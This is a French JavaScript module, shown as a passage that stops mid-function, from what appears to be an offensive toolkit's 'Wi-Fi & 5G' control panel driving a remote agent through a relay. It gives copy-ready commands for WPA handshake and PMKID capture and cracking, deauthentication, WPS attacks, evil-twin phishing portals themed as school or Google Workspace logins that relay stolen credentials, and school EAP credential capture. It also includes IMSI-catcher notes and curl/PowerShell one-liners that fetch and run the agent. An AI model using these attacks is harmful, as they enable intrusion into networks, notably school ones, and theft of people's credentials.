/* KRISTIYAN — Wi-Fi & 5G (module autonome)
   Hub #hub-wifi : scan des réseaux, récupération des PSK enregistrés, capture
   PMKID/handshake, queue hashcat, portail captif, wardriving.
   Le navigateur ne peut pas piloter une carte radio : ce module est le poste de
   commande. L'exécution se fait sur wifi-agent.js (PC de l'opérateur), relié par
   le bus /_kp/bus du relais. Raccourci clavier : 8. */
(function () {
  "use strict";

  function $(id) { return document.getElementById(id); }
  function esc(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c];
    });
  }
  function copy(text) {
    if (typeof copyText === "function") return copyText(text, "Copié !");
    if (navigator.clipboard) navigator.clipboard.writeText(text).catch(function () {});
  }
  function toast(msg, type) {
    if (typeof showToast === "function") showToast(msg, type || "info");
  }
  function relay() {
    var hit = localStorage.getItem("kp_bus_relay");
    if (hit) return hit.replace(/\/+$/, "");
    try {
      if (typeof proxyOriginBase === "function") return String(proxyOriginBase()).replace(/\/+$/, "");
    } catch (e) {}
    return "";
  }
  function busKey() {
    return localStorage.getItem("kp_bus_key") || "";
  }
  function busUrl(path, extra) {
    var p = [];
    var k = busKey();
    if (k) p.push("key=" + encodeURIComponent(k));
    if (extra) p.push(extra);
    return relay() + "/_kp/bus" + path + (p.length ? "?" + p.join("&") : "");
  }
  function agentSid() {
    return localStorage.getItem("kp_wifi_sid") || "";
  }

  async function busJson(path, opts, extra) {
    var r = await fetch(busUrl(path, extra), Object.assign({ cache: "no-store" }, opts || {}));
    if (!r.ok) throw new Error("bus HTTP " + r.status);
    return r.json();
  }
  async function busCmd(cmd, arg) {
    var sid = agentSid();
    if (!sid) throw new Error("aucun agent sélectionné");
    if (!relay()) throw new Error("relais non configuré");
    await busJson("/cmd", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ sid: sid, cmd: cmd, arg: arg || "" })
    });
  }

  /* ------------------------------------------------------------ commandes -- */

  var CMDS = {
    pmkid: {
      title: "Capture PMKID (sans client connecté)",
      lines: [
        "hcxdumptool -i wlan0 -w capture.pcapng --enable_status=1",
        "hcxpcapngtool -o capture.22000 capture.pcapng",
        "hashcat -m 22000 capture.22000 rockyou.txt"
      ],
      note: "PMKID = RSN IE du beacon + EAPOL M1. Marche sans client. Carte en mode monitor obligatoire."
    },
    hc: {
      title: "Capture handshake 4-way",
      lines: [
        "hcxdumptool -i wlan0 -w capture.pcapng --enable_status=1 --filterlist_ap=targets.txt --filtermode=2",
        "hcxpcapngtool -o capture.22000 capture.pcapng",
        "hashcat -m 22000 capture.22000 rockyou.txt -r best64.rule"
      ],
      note: "Forcer un client à se reconnecter : deauth ciblé ou attente du roam. --filtermode=2 ne garde que ta cible."
    },
    deauth: {
      title: "Deauth ciblé (relance la capture)",
      lines: [
        "aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0",
        "mdk4 wlan0 d -b targets.txt -c 6"
      ],
      note: "5 trames suffisent, plus = bruit inutile et détection. 6 GHz : pas de deauth classique (WPA3/PMF obligatoire)."
    },
    sae: {
      title: "WPA3 / SAE",
      lines: [
        "hcxdumptool -i wlan0 -w sae.pcapng --enable_status=1 --sae",
        "hcxpcapngtool -o sae.22000 sae.pcapng",
        "hashcat -m 22000 sae.22000 rockyou.txt"
      ],
      note: "PMF rend le deauth inopérant : il faut attendre une association réelle. hashcat ≥ 6.2 gère le SAE en -m 22000 ; aircrack-ng, non."
    },
    wps: {
      title: "WPS (Pixie Dust / PIN)",
      lines: [
        "reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -vv -K 1",
        "wash -i wlan0",
        "bully -b AA:BB:CC:DD:EE:FF -d wlan0 -v 3"
      ],
      note: "Pixie Dust (-K 1) casse en secondes sur les puces RTL819x/MediaTek anciennes. WPS 2.0 avec lockout : abandonne."
    },
    ew: {
      title: "Evil twin + portail captif",
      lines: [
        "airbase-ng -e 'FREE_WIFI' -c 6 wlan0",
        "hostapd evil.conf",
        "dnsmasq -C dnsmasq.conf --dhcp-option=6,10.0.0.1",
        "node wifi-agent.js portal --port 80"
      ],
      note: "SSID identique + signal plus fort = les clients viennent seuls. L'agent sert la page et remonte les identifiants sur le bus."
    },
    eap: {
      title: "802.1X / RADIUS scolaire (EAP)",
      lines: [
        "eaphammer -i wlan0 --channel 6 --auth wpa-eap --essid 'SCHOOL-WIFI' --creds",
        "eaphammer -i wlan0 --auth wpa-eap --essid 'SCHOOL-WIFI' --captive-portal",
        "hostapd-mana mana.conf",
        "asleap -C 00:11:22 -R 33:44:55 -W dict.txt"
      ],
      note: "EAP-PEAP/MSCHAPv2 : le hash NetNTLMv1 capté se casse hors ligne (asleap) ou se relaie. EAP-TLS avec certificat = pas de capture utile."
    },
    gsm: {
      title: "5G / LTE — interception",
      lines: [
        "srsran gNB (ZMQ) + srsUE + 5G core Open5GS",
        "osmocomm / gr-gsm : scan ARFCN + capture BCCH",
        "LTE-Catcher (IMSI catcher) : SDR + srsRAN en mode eNB",
        "simtrace2 / pcsc-tools : lecture SIM, APDU"
      ],
      note: "5G SA chiffre l'IMSI (SUCI) : plus de capture en clair comme en 4G. Les IMSI catchers réels attaquent la 2G/4G en forçant le downgrade."
    }
  };

  /* ------------------------------------------------------------------ hub -- */

  function buildHub() {
    if ($("hub-wifi")) return;
    var main = document.querySelector("main") || document.body;
    var sec = document.createElement("section");
    sec.id = "hub-wifi";
    sec.className = "hub-view hidden flex-1 max-w-[1360px] w-full mx-auto px-4 sm:px-8 py-8 space-y-6";

    sec.innerHTML =
      '<div class="flex flex-wrap items-end justify-between gap-4">' +
        '<div><div class="font-mono text-[11px] text-sapphire-ice tracking-[0.2em] uppercase">Radio • 802.11 • 5G</div>' +
        '<h1 class="font-display font-extrabold text-3xl sm:text-4xl text-white mt-1">Wi-Fi &amp; 5G</h1></div>' +
        '<div id="wifiStatus" class="font-mono text-xs text-steel glass-card px-3.5 py-2 rounded-xl">agent hors ligne</div>' +
      "</div>" +

      '<div class="glass-card rounded-2xl p-4 flex flex-wrap items-center gap-2">' +
        '<input id="wifiRelay" placeholder="URL du relais" class="flex-1 min-w-[200px] px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
        '<input id="wifiKey" placeholder="clé bus" class="w-32 px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
        '<select id="wifiSid" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono"><option value="">— agent —</option></select>' +
        '<button id="wifiConnect" class="px-3 py-2 rounded-xl btn-primary text-xs text-white">Connecter</button>' +
        '<button id="wifiCmdBtn" class="px-3 py-2 rounded-xl btn-glass text-xs text-emerald-300" title="Commande pret-a-collery pour lancer l agent sans telecharger">Activer sans telecharger</button>' +
        '<a href="wifi-agent/wifi-agent.js" download class="px-3 py-2 rounded-xl btn-glass text-xs text-sapphire-ice">Télécharger l\'agent</a>' +
      "</div>" +

      '<div id="wifiCmdPanel" class="hidden glass-card rounded-2xl p-4 space-y-3">' +
        '<div class="flex items-center justify-between gap-2">' +
          '<div class="font-display font-bold text-white text-sm">Activer l\'agent sans telecharger</div>' +
          '<button id="wifiCmdClose" class="btn-glass px-2.5 py-1 rounded-lg text-[11px] text-steel">fermer</button>' +
        '</div>' +
        '<div class="font-mono text-[11px] text-steel leading-relaxed">' +
          'Le fichier est servi par le relais lui-meme : aucune page a ouvrir, aucun bouton de telechargement a cliquer.<br/>' +
          'Colle une ligne dans un terminal, sur une machine avec une carte Wi-Fi (<b class="text-white">pas le Chromebook</b>).' +
        '</div>' +
        '<div class="space-y-1">' +
          '<div class="font-mono text-[10px] text-sapphire-ice">Windows - PowerShell</div>' +
          '<textarea id="wifiCmdPs" rows="3" readonly class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono"></textarea>' +
          '<button data-copycmd="ps" class="w-full btn-glass py-1.5 rounded-lg text-[11px] text-white">Copier PowerShell</button>' +
        '</div>' +
        '<div class="space-y-1">' +
          '<div class="font-mono text-[10px] text-sapphire-ice">macOS / Linux / Termux</div>' +
          '<textarea id="wifiCmdSh" rows="2" readonly class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono"></textarea>' +
          '<button data-copycmd="sh" class="w-full btn-glass py-1.5 rounded-lg text-[11px] text-white">Copier sh</button>' +
        '</div>' +
        '<div class="grid grid-cols-2 gap-2">' +
          '<input id="wifiCmdSid" placeholder="nom de cet agent (mon-pc)" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
          '<button id="wifiCmdBuild" class="btn-primary py-2 rounded-xl text-xs text-white">Regenerer</button>' +
        '</div>' +
        '<div class="font-mono text-[10px] text-steel">Pas de Node sur la machine ? <b class="text-white">winget install OpenJS.NodeJS</b> (Windows) ou <b class="text-white">apt install nodejs</b>. Node est la seule dependance de l\'agent.</div>' +
        '<div class="font-mono text-[10px] text-amber-300">Alternative zero-install : ouvre <span id="wifiCmdUrl" class="break-all text-white">-</span>, Ctrl+A / Ctrl+C, colle dans un fichier wifi-agent.js, puis <b class="text-white">node wifi-agent.js --relay ... --sid ...</b>.</div>' +
      '</div>' +

      '<div class="flex flex-wrap gap-2" id="wifiTabs">' +
        ["scan:📡 Scan", "crack:🔓 Crack", "cb:💻 Chromebook", "fiveg:📶 5G", "school:🏫 École", "drive:🗺 Wardriving"].map(function (x, i) {
          var p = x.split(":");
          return '<button data-wtab="' + p[0] + '" class="wtab btn-glass px-3.5 py-2 rounded-xl text-xs text-white' +
            (i === 0 ? " nav-pill-active" : "") + '">' + p[1] + "</button>";
        }).join("") +
      "</div>" +

      /* ---- scan ---- */
      '<div data-wpanel="scan" class="space-y-4">' +
        '<div class="flex flex-wrap gap-2">' +
          '<button data-wcmd="scan" class="btn-primary px-4 py-2 rounded-xl text-xs text-white font-semibold">Scanner les réseaux</button>' +
          '<button data-wcmd="profiles" class="btn-glass px-4 py-2 rounded-xl text-xs text-white">Profils + PSK enregistrés</button>' +
          '<button data-wcmd="portal" class="btn-glass px-4 py-2 rounded-xl text-xs text-white">Portail captif</button>' +
        "</div>" +
        '<div class="glass-card rounded-2xl overflow-hidden">' +
          '<div class="overflow-auto max-h-[52vh]"><table class="w-full text-left text-[11px] font-mono">' +
            '<thead class="sticky top-0 bg-obsidian/95 text-steel uppercase tracking-wider text-[10px]">' +
              "<tr><th class=\"px-3 py-2\">SSID</th><th class=\"px-3 py-2\">BSSID</th><th class=\"px-3 py-2\">Bande</th>" +
              "<th class=\"px-3 py-2\">Canal</th><th class=\"px-3 py-2\">Signal</th><th class=\"px-3 py-2\">Auth</th>" +
              "<th class=\"px-3 py-2\">Chiffr.</th><th class=\"px-3 py-2\"></th></tr></thead>" +
            '<tbody id="wifiRows"><tr><td colspan="8" class="px-3 py-6 text-center text-steel">Aucun scan. Connecte l\'agent puis lance « Scanner ».</td></tr></tbody>' +
          "</table></div>" +
        "</div>" +
        '<div id="wifiLog" class="glass-card rounded-2xl p-3 h-32 overflow-auto font-mono text-[11px] text-slate-300 whitespace-pre-wrap">—</div>' +
      "</div>" +

      /* ---- crack ---- */
      '<div data-wpanel="crack" class="hidden grid grid-cols-1 lg:grid-cols-2 gap-4">' +
        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">Casse hors ligne</div>' +
          '<input id="wifiHashFile" type="file" accept=".22000,.hc22000,.cap,.pcapng,.16800" class="w-full text-[11px] text-steel file:mr-2 file:px-3 file:py-1.5 file:rounded-lg file:border-0 file:bg-white/10 file:text-white file:text-[11px]" />' +
          '<div class="grid grid-cols-2 gap-2">' +
            '<input id="wifiWordlist" value="rockyou.txt" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono" />' +
            '<input id="wifiRules" placeholder="best64.rule" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono" />' +
          "</div>" +
          '<select id="wifiMode" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono">' +
            '<option value="22000">22000 — PMKID + EAPOL (hcxtools 6.x)</option>' +
            '<option value="2500">2500 — EAPOL legacy (aircrack)</option>' +
            '<option value="16800">16800 — PMKID seul</option>' +
          "</select>" +
          '<div class="flex gap-2">' +
            '<button id="wifiGenHash" class="flex-1 btn-glass py-2 rounded-xl text-xs text-white">Générer la commande</button>' +
            '<button id="wifiRunHash" class="flex-1 btn-primary py-2 rounded-xl text-xs text-white">Lancer sur l\'agent</button>' +
          "</div>" +
          '<pre id="wifiHashOut" class="text-[11px] font-mono text-sapphire-ice bg-obsidian/80 border border-white/10 rounded-xl p-3 h-28 overflow-auto whitespace-pre-wrap">—</pre>' +
          '<div id="wifiCrackResults" class="font-mono text-[11px] text-emerald-300 space-y-1"></div>' +
        "</div>" +
        '<div class="space-y-3" id="wifiMoves"></div>' +
      "</div>" +

      /* ---- chromebook ---- */
      '<div data-wpanel="cb" class="hidden grid grid-cols-1 lg:grid-cols-2 gap-4">' +

        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">📷 QR de partage → mot de passe</div>' +
          '<div class="font-mono text-[10px] text-steel">Le partage de connexion d\'un téléphone affiche un QR. Une capture d\'écran suffit : le PSK est dedans.</div>' +
          '<input id="cbQrFile" type="file" accept="image/*" class="w-full text-[11px] text-steel file:mr-2 file:px-3 file:py-1.5 file:rounded-lg file:border-0 file:bg-white/10 file:text-white file:text-[11px]" />' +
          '<textarea id="cbQrText" rows="2" placeholder="ou colle la chaîne WIFI:T:WPA;S:...;P:...;;" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-[11px] text-white font-mono"></textarea>' +
          '<button id="cbQrParse" class="w-full btn-glass py-2 rounded-xl text-xs text-white">Décoder</button>' +
          '<div id="cbQrOut" class="font-mono text-[11px] text-emerald-300 break-all">—</div>' +
        "</div>" +

        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">🔢 WPS — PIN et checksum</div>' +
          '<input id="cbBssid" placeholder="BSSID AA:BB:CC:DD:EE:FF" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
          '<div class="flex gap-2">' +
            '<button id="cbWpsCalc" class="flex-1 btn-glass py-2 rounded-xl text-xs text-white">PIN courants</button>' +
            '<button id="cbWpsSum" class="flex-1 btn-glass py-2 rounded-xl text-xs text-white">Checksum</button>' +
          "</div>" +
          '<div id="cbWpsOut" class="font-mono text-[11px] text-emerald-300 break-all">—</div>' +
          '<div class="font-mono text-[10px] text-steel">Checksum = spec WPS (poids 3/1). PIN D-Link = dérivé du BSSID, présent sur les puces Realtek anciennes.</div>' +
        "</div>" +

        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">🎣 Portail prêt en 1 clic</div>' +
          '<input id="cbPortalSsid" value="SCHOOL-WIFI" placeholder="SSID à cloner" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
          '<div class="grid grid-cols-2 gap-2">' +
            '<input id="cbPortalPort" value="80" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono" />' +
            '<select id="cbPortalTheme" class="px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono">' +
              '<option value="school">Portail scolaire</option><option value="google">Google Workspace</option><option value="hotel">Hôtel / WiFi invité</option>' +
            "</select></div>" +
          '<button id="cbPortalHost" class="w-full btn-glass py-2 rounded-xl text-xs text-emerald-300 font-semibold">Heberger sur le relais (aucune installation)</button>' +
          '<button id="cbPortalGo" class="w-full btn-primary py-2 rounded-xl text-xs font-semibold text-white">Déployer sur l\'agent</button>' +
          '<div class="font-mono text-[10px] text-steel">L\'agent doit tourner sur un appareil hors Chromebook (PC, téléphone en hotspot, Raspberry Pi).</div>' +
        "</div>" +

        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">💻 ChromeOS — ce qui existe vraiment</div>' +
          '<div id="cbCrosh" class="space-y-1 font-mono text-[11px] text-slate-300"></div>' +
          '<button id="cbCroshCopy" class="w-full btn-glass py-2 rounded-xl text-xs text-white">Copier la fiche</button>' +
          '<div class="font-mono text-[10px] text-steel">crosh ne scanne pas le Wi-Fi : ChromeOS n\'expose ni monitor mode ni trames brutes. Ce qui marche depuis un Chromebook, c\'est le portail, le QR et le social.</div>' +
        "</div></div>" +

      /* ---- 5g ---- */
      '<div data-wpanel="fiveg" class="hidden space-y-4">' +
        '<div class="glass-card rounded-2xl p-5 space-y-3">' +
          '<div class="font-display font-bold text-white">Réalité du terrain</div>' +
          '<div class="text-[12px] text-steel leading-relaxed space-y-2">' +
            "<p><b class=\"text-white\">5G SA</b> chiffre l'IMSI en SUCI dès l'attachement. Un « IMSI catcher 5G » n'a plus de prise sur l'identité en clair : il doit forcer le repli vers 4G/2G, où l'IMSI voyage nu.</p>" +
            "<p><b class=\"text-white\">eSIM / profils partagés</b> ne se copient pas depuis une page web : la clé vit dans l'element sécurité (eSE/UICC), jamais exposée au système d'exploitation.</p>" +
            "<p><b class=\"text-white\">Tethering / hotspot</b> d'un téléphone : le PSK est en clair dans le QR de partage et dans le profil du client. C'est le chemin réel — voir « Profils + PSK ».</p>" +
          "</div>" +
        "</div>" +
        '<div class="grid grid-cols-1 md:grid-cols-2 gap-4" id="wifiFivegCards"></div>' +
      "</div>" +

      /* ---- school ---- */
      '<div data-wpanel="school" class="hidden grid grid-cols-1 lg:grid-cols-2 gap-4" id="wifiSchoolCards"></div>' +

      /* ---- wardriving ---- */
      '<div data-wpanel="drive" class="hidden space-y-4">' +
        '<div class="flex flex-wrap gap-2">' +
          '<button id="wifiDriveStart" class="btn-primary px-4 py-2 rounded-xl text-xs text-white font-semibold">Démarrer</button>' +
          '<button id="wifiDriveStop" class="btn-glass px-4 py-2 rounded-xl text-xs text-white">Arrêter</button>' +
          '<button id="wifiDriveExport" class="btn-glass px-4 py-2 rounded-xl text-xs text-white">Exporter GeoJSON</button>' +
          '<span id="wifiDriveCount" class="font-mono text-[11px] text-steel self-center">0 point</span>' +
        "</div>" +
        '<div id="wifiDriveList" class="glass-card rounded-2xl p-3 h-64 overflow-auto font-mono text-[11px] text-slate-300 space-y-1">—</div>' +
      "</div>";

    main.appendChild(sec);

    /* nav */
    document.querySelectorAll("nav").forEach(function (nav) {
      if (nav.querySelector('[data-hub="wifi"]')) return;
      if (!nav.querySelector(".hub-tab")) return;
      var isDock = nav.classList.contains("mobile-safe-dock") || /fixed bottom/.test(nav.className);
      var b = document.createElement("button");
      b.dataset.hub = "wifi";
      b.textContent = "📡 Wi-Fi";
      b.className = isDock
        ? "hub-tab text-steel py-1.5 rounded-xl flex flex-col items-center justify-center gap-0.5 text-[10px] font-mono"
        : "hub-tab text-steel hover:text-white px-3 py-1.5 rounded-lg text-xs font-mono";
      b.addEventListener("click", function () { switchHub("wifi"); });
      nav.appendChild(b);
    });

    /* cartes statiques */
    function cmdCard(key) {
      var c = CMDS[key];
      return '<div class="glass-card rounded-2xl p-4 space-y-2">' +
        '<div class="flex items-start justify-between gap-2"><div class="font-display font-bold text-sm text-white">' + esc(c.title) + "</div>" +
        '<button data-copycmd="' + key + '" class="shrink-0 px-2 py-1 rounded-lg btn-glass text-[10px] text-white">copier</button></div>' +
        c.lines.map(function (l) {
          return '<code class="block break-all text-[11px] font-mono text-sapphire-ice bg-obsidian/80 border border-white/10 rounded-lg px-2 py-1.5">' + esc(l) + "</code>";
        }).join("") +
        '<div class="text-[10px] text-steel leading-relaxed">' + esc(c.note) + "</div></div>";
    }
    $("wifiMoves").innerHTML = ["pmkid", "hc", "deauth", "sae", "wps", "ew"].map(cmdCard).join("");
    $("wifiFivegCards").innerHTML = ["gsm"].map(cmdCard).join("") +
      '<div class="glass-card rounded-2xl p-4 space-y-2"><div class="font-display font-bold text-sm text-white">Matériel réel</div>' +
      ["USRP B210 / LimeSDR Mini 2.0 — 70 MHz → 3.8 GHz, full duplex",
       "BladeRF 2.0 micro xA4 — 47 MHz → 6 GHz, 2x2",
       "HackRF One — 1 MHz → 6 GHz, half duplex (scan seulement)",
       "SIM: simtrace2 + pySim pour lire/écrire les APDU",
       "Core: Open5GS + srsRAN Project 24.x, gNB en ZMQ pour test"
      ].map(function (l) { return '<div class="text-[11px] font-mono text-slate-300">• ' + esc(l) + "</div>"; }).join("") + "</div>";
    $("wifiSchoolCards").innerHTML = ["eap", "ew"].map(cmdCard).join("") +
      '<div class="glass-card rounded-2xl p-4 space-y-2"><div class="font-display font-bold text-sm text-white">Ce qui marche vraiment</div>' +
      ["Captive portal cloné → identifiants en clair (le plus fiable)",
       "EAP-PEAP sans validation de certificat → MSCHAPv2 capté puis cassé",
       "EAP-TLS avec épinglage → rien à faire hors ligne",
       "Portail invité scolaire souvent sans isolation client → rebond vers le LAN",
       "MAC filtering : 30 s de sniff puis usurpation",
       "WPA-Enterprise ne protège pas l'après-auth : chiffrement par client, pas par réseau"
      ].map(function (l) { return '<div class="text-[11px] text-steel">• ' + esc(l) + "</div>"; }).join("") + "</div>";
  }

  /* ------------------------------------------------------------- contrôle -- */

  var scanItems = [];
  var drivePoints = [];
  var driveWatch = null;

  function logLine(t) {
    var el = $("wifiLog");
    if (!el) return;
    var d = document.createElement("div");
    d.textContent = new Date().toLocaleTimeString("fr-FR") + "  " + t;
    if (el.textContent === "—") el.textContent = "";
    el.appendChild(d);
    el.scrollTop = el.scrollHeight;
  }

  function paintScan(items) {
    scanItems = items || [];
    var tb = $("wifiRows");
    if (!tb) return;
    if (!scanItems.length) {
      tb.innerHTML = '<tr><td colspan="8" class="px-3 py-6 text-center text-steel">Aucun réseau remonté.</td></tr>';
      return;
    }
    tb.innerHTML = scanItems.map(function (r) {
      var sig = parseInt(String(r.signal || "").replace("%", ""), 10);
      var bars = isNaN(sig) ? "" : sig >= 75 ? "▂▄▆█" : sig >= 50 ? "▂▄▆" : sig >= 25 ? "▂▄" : "▂";
      var open = /open|ouvert|none/i.test(r.auth || "");
      return "<tr class=\"border-t border-white/5 hover:bg-white/5\">" +
        '<td class="px-3 py-2 text-white">' + esc(r.ssid || "(caché)") + "</td>" +
        '<td class="px-3 py-2 text-sapphire-ice">' + esc(r.bssid) + "</td>" +
        '<td class="px-3 py-2">' + esc(r.band || "—") + "</td>" +
        '<td class="px-3 py-2">' + esc(r.channel || "—") + "</td>" +
        '<td class="px-3 py-2 ' + (sig >= 60 ? "text-emerald-300" : "text-amber-300") + '">' + esc(r.signal || "—") + " " + bars + "</td>" +
        '<td class="px-3 py-2 ' + (open ? "text-rose-300" : "text-steel") + '">' + esc(r.auth || "—") + "</td>" +
        '<td class="px-3 py-2 text-steel">' + esc(r.cipher || "—") + "</td>" +
        '<td class="px-3 py-2"><button data-target="' + esc(r.bssid) + '" data-ssid="' + esc(r.ssid) + '" class="px-2 py-1 rounded-md btn-glass text-[10px] text-white">cibler</button></td>' +
      "</tr>";
    }).join("");
  }

  function paintProfiles(items) {
    var tb = $("wifiRows");
    if (!tb) return;
    if (!items || !items.length) { logLine("aucun profil enregistré"); return; }
    tb.innerHTML = items.map(function (p) {
      return "<tr class=\"border-t border-white/5 hover:bg-white/5\">" +
        '<td class="px-3 py-2 text-white">' + esc(p.ssid) + "</td>" +
        '<td class="px-3 py-2 text-steel" colspan="4">' + esc(p.auth || "") + "</td>" +
        '<td class="px-3 py-2 text-emerald-300 font-mono" colspan="2">' + esc(p.key ? p.key : "—") + "</td>" +
        '<td class="px-3 py-2"><button data-copyp="' + esc(p.key || "") + '" class="px-2 py-1 rounded-md btn-glass text-[10px] text-white">copier</button></td>' +
      "</tr>";
    }).join("");
    logLine(items.length + " profil(s) lu(s), " + items.filter(function (p) { return p.key; }).length + " PSK en clair");
  }

  /* --------------------------------------------------------- bus polling -- */

  var pollTimer = null;
  var lastEventTs = 0;

  async function pollOnce() {
    var sid = agentSid();
    if (!sid || !relay()) return;
    try {
      var d = await busJson("/events", null, "sid=" + encodeURIComponent(sid));
      var evs = (d.events || []).filter(function (e) { return (e.ts || 0) > lastEventTs; });
      if (!evs.length) return;
      lastEventTs = evs[evs.length - 1].ts || lastEventTs;
      evs.forEach(function (e) {
        if (e.kind === "scan" && e.items) paintScan(e.items);
        else if (e.kind === "profiles" && e.items) paintProfiles(e.items);
        else if (e.kind === "result") {
          logLine(e.text || "");
          if (/cracked|trouvé/i.test(e.text || "")) {
            var box = $("wifiCrackResults");
            if (box) box.textContent = "✓ " + e.text;
          }
        } else if (e.kind === "stdout") logLine(e.text || "");
        else if (e.kind === "creds") {
          logLine("PORTAL " + (e.user || "?") + ":" + (e.pass || "?"));
          var c = $("wifiCrackResults");
          if (c) c.textContent = "portail → " + (e.user || "?") + " : " + (e.pass || "?");
        }
      });
    } catch (e) { /* relais coupé : on retente */ }
  }

  async function refreshSessions() {
    try {
      var d = await busJson("/sessions");
      var sel = $("wifiSid");
      if (!sel) return;
      var cur = agentSid();
      var list = (d.sessions || []).filter(function (s) { return Date.now() - s.ts < 300000; });
      sel.innerHTML = '<option value="">— agent —</option>' + list.map(function (s) {
        return '<option value="' + esc(s.sid) + '"' + (s.sid === cur ? " selected" : "") + ">" +
          esc(s.name) + " · " + esc((s.platform || "").slice(0, 22)) + "</option>";
      }).join("");
      var st = $("wifiStatus");
      if (st) {
        st.textContent = cur ? (list.some(function (s) { return s.sid === cur; }) ? "agent lié" : "agent muet") : "agent hors ligne";
        st.className = "font-mono text-xs px-3.5 py-2 rounded-xl glass-card " + (cur ? "text-emerald-300" : "text-steel");
      }
    } catch (e) {
      var st2 = $("wifiStatus");
      if (st2) { st2.textContent = "relais injoignable"; st2.className = "font-mono text-xs px-3.5 py-2 rounded-xl glass-card text-rose-300"; }
    }
  }

  function startPolling() {
    if (pollTimer) return;
    pollTimer = setInterval(pollOnce, 2500);
    setInterval(refreshSessions, 9000);
  }

  /* ------------------------------------------------------------ interactions -- */

  function bindHub() {
    var sec = $("hub-wifi");
    if (!sec || sec.dataset.bound) return;
    sec.dataset.bound = "1";

    $("wifiRelay").value = relay();
    $("wifiKey").value = busKey();
    refreshSessions();
    startPolling();

    $("wifiConnect").addEventListener("click", function () {
      var r = $("wifiRelay").value.trim().replace(/\/+$/, "");
      var k = $("wifiKey").value.trim();
      var sid = $("wifiSid").value;
      if (r) localStorage.setItem("kp_bus_relay", r);
      localStorage.setItem("kp_bus_key", k);
      if (sid) localStorage.setItem("kp_wifi_sid", sid);
      lastEventTs = 0;
      logLine("relais configuré" + (sid ? " · agent " + sid : ""));
      refreshSessions();
    });

    $("wifiSid").addEventListener("change", function () {
      localStorage.setItem("kp_wifi_sid", this.value);
      lastEventTs = 0;
      refreshSessions();
    });

    /* activation sans telechargement */
    function agentCmd() {
      var r = ($("wifiRelay").value || relay() || "").trim().replace(/\/+$/, "");
      var k = ($("wifiKey").value || "").trim();
      var raw = ($("wifiCmdSid").value || $("wifiSid").value || "mon-pc").trim();
      var sid = raw.replace(/[^a-zA-Z0-9._-]/g, "").slice(0, 40) || "mon-pc";
      $("wifiCmdSid").value = sid;
      var src = r + "/agent";
      var keyArg = k ? " --key '" + k.replace(/'/g, "") + "'" : "";
      $("wifiCmdUrl").textContent = src || "-";
      if (!r) {
        $("wifiCmdPs").value = "renseigne d'abord l'URL du relais";
        $("wifiCmdSh").value = "renseigne d'abord l'URL du relais";
        return;
      }
      $("wifiCmdPs").value =
        'powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr ' + src +
        ' -OutFile $env:TEMP\\wifi-agent.js; node $env:TEMP\\wifi-agent.js --relay ' + r + keyArg + ' --sid ' + sid + '"';
      $("wifiCmdSh").value =
        "curl -fsSL " + src + " -o wifi-agent.js && node wifi-agent.js --relay " + r + keyArg + " --sid " + sid;
    }

    $("wifiCmdSid").value = localStorage.getItem("kp_cmd_sid") || "";
    $("wifiCmdSid").addEventListener("change", function () {
      localStorage.setItem("kp_cmd_sid", this.value);
      agentCmd();
    });
    $("wifiRelay").addEventListener("input", agentCmd);
    $("wifiKey").addEventListener("input", agentCmd);
    $("wifiCmdBuild").addEventListener("click", agentCmd);
    $("wifiCmdBtn").addEventListener("click", function () {
      var p = $("wifiCmdPanel");
      p.classList.toggle("hidden");
      if (!p.classList.contains("hidden")) agentCmd();
    });
    $("wifiCmdClose").addEventListener("click", function () { $("wifiCmdPanel").classList.add("hidden"); });
    $("wifiCmdPanel").addEventListener("click", function (e) {
      var b = e.target.closest("[data-copycmd]");
      if (!b) return;
      var ta = b.getAttribute("data-copycmd") === "ps" ? $("wifiCmdPs") : $("wifiCmdSh");
      copy(ta.value);
      toast("Commande copiee.", "info");
    });

    /* onglets */
    $("wifiTabs").addEventListener("click", function (e) {
      var b = e.target.closest("[data-wtab]");
      if (!b) return;
      var key = b.dataset.wtab;
      sec.querySelectorAll("[data-wtab]").forEach(function (x) {
        x.classList.toggle("nav-pill-active", x === b);
      });
      sec.querySelectorAll("[data-wpanel]").forEach(function (p) {
        p.classList.toggle("hidden", p.dataset.wpanel !== key);
      });
    });

    /* commandes */
    sec.addEventListener("click", async function (e) {
      var c = e.target.closest("[data-wcmd]");
      if (c) {
        var cmd = c.dataset.wcmd;
        try {
          await busCmd(cmd, cmd === "portal" ? "80" : "");
          logLine("→ " + cmd + " envoyé à l'agent");
        } catch (err) { toast(err.message, "error"); }
        return;
      }
